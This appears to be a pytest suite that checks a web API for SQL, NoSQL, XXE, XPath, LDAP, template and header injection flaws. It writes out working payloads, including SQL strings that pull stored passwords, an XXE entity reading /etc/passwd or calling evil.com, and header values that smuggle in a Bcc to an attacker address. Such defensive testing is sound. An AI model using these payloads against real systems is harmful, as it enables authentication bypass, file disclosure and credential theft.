"""
Advanced Injection Tests

Sophisticated injection attack vectors beyond basic SQL injection.
Tests for NoSQL injection, LDAP injection, XML injection, and more.
"""
import pytest
import json


class TestBlindSQLInjection:
    """Tests for blind SQL injection vulnerabilities"""

    def test_time_based_blind_sqli(self, api):
        """
        Test: Time-based blind SQL injection
        Technique: If vulnerable, response time will be significantly longer
        """
        import time

        # Normal request baseline
        start = time.time()
        api.post('/api/login', json={'username': 'test', 'password': 'test'})
        baseline = time.time() - start

        # Time-based payload (SQLite)
        # If vulnerable, this will cause a delay
        payloads = [
            "admin' AND (SELECT COUNT(*) FROM sqlite_master)>0 --",
            "' OR SLEEP(2) --",
            "'; WAITFOR DELAY '0:0:2' --",
        ]

        for payload in payloads:
            start = time.time()
            api.post('/api/login', json={'username': payload, 'password': 'x'})
            elapsed = time.time() - start

            # If response took significantly longer, might be vulnerable
            if elapsed > baseline + 1.5:
                pytest.fail(f"VULNERABLE: Time-based blind SQLi detected with: {payload[:30]}...")

    def test_boolean_based_blind_sqli(self, api):
        """
        Test: Boolean-based blind SQL injection
        Technique: Different responses for true/false conditions
        """
        # True condition
        true_payload = "admin' AND '1'='1' --"
        true_response = api.post('/api/login', json={
            'username': true_payload,
            'password': 'x'
        })

        # False condition
        false_payload = "admin' AND '1'='2' --"
        false_response = api.post('/api/login', json={
            'username': false_payload,
            'password': 'x'
        })

        # If responses differ significantly, boolean-based SQLi might work
        if true_response.status_code != false_response.status_code:
            if true_response.status_code == 200:
                pytest.fail("VULNERABLE: Boolean-based blind SQLi - true condition bypasses auth")

    def test_error_based_sqli_extraction(self, api):
        """
        Test: Error-based SQL injection for data extraction
        """
        extraction_payloads = [
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1))) --",
            "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT password FROM users),FLOOR(RAND(0)*2))x FROM users GROUP BY x)a) --",
            "' UNION SELECT NULL,sqlite_version(),NULL --",
        ]

        for payload in extraction_payloads:
            response = api.get('/api/products/search', params={'name': payload})

            if response.status_code == 200:
                # Check if sensitive data leaked in error
                if 'password' in response.text.lower() or 'version' in response.text.lower():
                    pytest.fail(f"VULNERABLE: Error-based SQLi data extraction")


class TestNoSQLInjection:
    """Tests for NoSQL injection (MongoDB-style)"""

    def test_nosql_auth_bypass(self, api):
        """
        Test: NoSQL injection authentication bypass
        """
        # MongoDB-style injection payloads
        payloads = [
            {'username': {'$gt': ''}, 'password': {'$gt': ''}},
            {'username': {'$ne': 'invalid'}, 'password': {'$ne': 'invalid'}},
            {'username': {'$regex': '.*'}, 'password': {'$regex': '.*'}},
        ]

        for payload in payloads:
            response = api.post('/api/login', json=payload)

            if response.status_code == 200:
                pytest.fail(f"VULNERABLE: NoSQL injection auth bypass with: {payload}")

    def test_nosql_data_extraction(self, api):
        """
        Test: NoSQL injection for data extraction using $where
        """
        payloads = [
            {'$where': 'this.password.length > 0'},
            {'$where': 'function() { return true; }'},
        ]

        for payload in payloads:
            response = api.get('/api/users/1', params=payload)

            if response.status_code == 200:
                data = response.json() if response.text else {}
                if 'password' in data:
                    pytest.fail("VULNERABLE: NoSQL $where injection exposed data")


class TestXMLInjection:
    """Tests for XML-related injection vulnerabilities"""

    def test_xxe_injection(self, api):
        """
        Test: XML External Entity (XXE) injection
        """
        xxe_payloads = [
            '''<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><user>&xxe;</user>''',
            '''<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]><user>&xxe;</user>''',
        ]

        for payload in xxe_payloads:
            response = api.post('/api/users', data=payload, headers={
                'Content-Type': 'application/xml'
            })

            # Check for signs of XXE
            if 'root:' in response.text or '/bin/bash' in response.text:
                pytest.fail("VULNERABLE: XXE injection - file disclosure")

    def test_xpath_injection(self, api):
        """
        Test: XPath injection
        """
        payloads = [
            "' or '1'='1",
            "admin' or '1'='1' or 'a'='a",
            "'] | //user/*[contains(., '",
        ]

        for payload in payloads:
            response = api.get('/api/users', params={'xpath': payload})

            if response.status_code == 200:
                try:
                    users = response.json()
                    if isinstance(users, list) and len(users) > 1:
                        pytest.fail(f"VULNERABLE: XPath injection returned multiple users")
                except:
                    pass


class TestLDAPSSInjection:
    """Tests for LDAP and Server-Side injection"""

    def test_ldap_injection(self, api):
        """
        Test: LDAP injection
        """
        payloads = [
            '*)(uid=*))(|(uid=*',
            'admin)(&)',
            'x)(|(password=*)',
        ]

        for payload in payloads:
            response = api.post('/api/login', json={
                'username': payload,
                'password': 'test'
            })

            # LDAP injection might return unexpected success or data
            if response.status_code == 200:
                data = response.json() if response.text else {}
                if 'users' in str(data) or isinstance(data.get('results'), list):
                    pytest.fail(f"VULNERABLE: LDAP injection with: {payload}")

    def test_ssti_injection(self, api):
        """
        Test: Server-Side Template Injection (SSTI)
        """
        ssti_payloads = [
            '{{7*7}}',  # Jinja2/Twig
            '${7*7}',   # FreeMarker/Velocity
            '<%= 7*7 %>', # ERB
            '#{7*7}',   # Ruby
            '*{7*7}',   # Thymeleaf
        ]

        for payload in ssti_payloads:
            response = api.get('/api/search', params={'q': payload})

            if '49' in response.text and payload not in response.text:
                pytest.fail(f"VULNERABLE: SSTI - template executed: {payload}")


class TestHeaderInjection:
    """Tests for HTTP header injection"""

    def test_host_header_injection(self, api):
        """
        Test: Host header injection
        """
        malicious_hosts = [
            'evil.com',
            'localhost\r\nX-Injected: header',
            'target.com@evil.com',
        ]

        for host in malicious_hosts:
            response = api.get('/health', headers={'Host': host})

            # Check if host is reflected unsafely
            if host in response.text or 'evil.com' in response.text:
                pytest.fail(f"VULNERABLE: Host header injection with: {host}")

    def test_crlf_injection(self, api):
        """
        Test: CRLF injection in headers
        """
        payloads = [
            'value\r\nX-Injected: true',
            'value%0d%0aX-Injected: true',
            'value\r\nSet-Cookie: evil=true',
        ]

        for payload in payloads:
            response = api.get('/api/search', params={'q': payload})

            # Check if header was injected
            if 'X-Injected' in str(response.headers):
                pytest.fail("VULNERABLE: CRLF header injection")

    def test_email_header_injection(self, api):
        """
        Test: Email header injection in contact forms
        """
        payloads = [
            'test@test.com\r\nBcc: attacker@evil.com',
            'test@test.com%0ACc: attacker@evil.com',
        ]

        for payload in payloads:
            response = api.post('/api/password-reset', json={'email': payload})

            # Should reject malformed email
            if response.status_code == 200:
                pytest.fail(f"VULNERABLE: Email header injection accepted: {payload[:30]}")
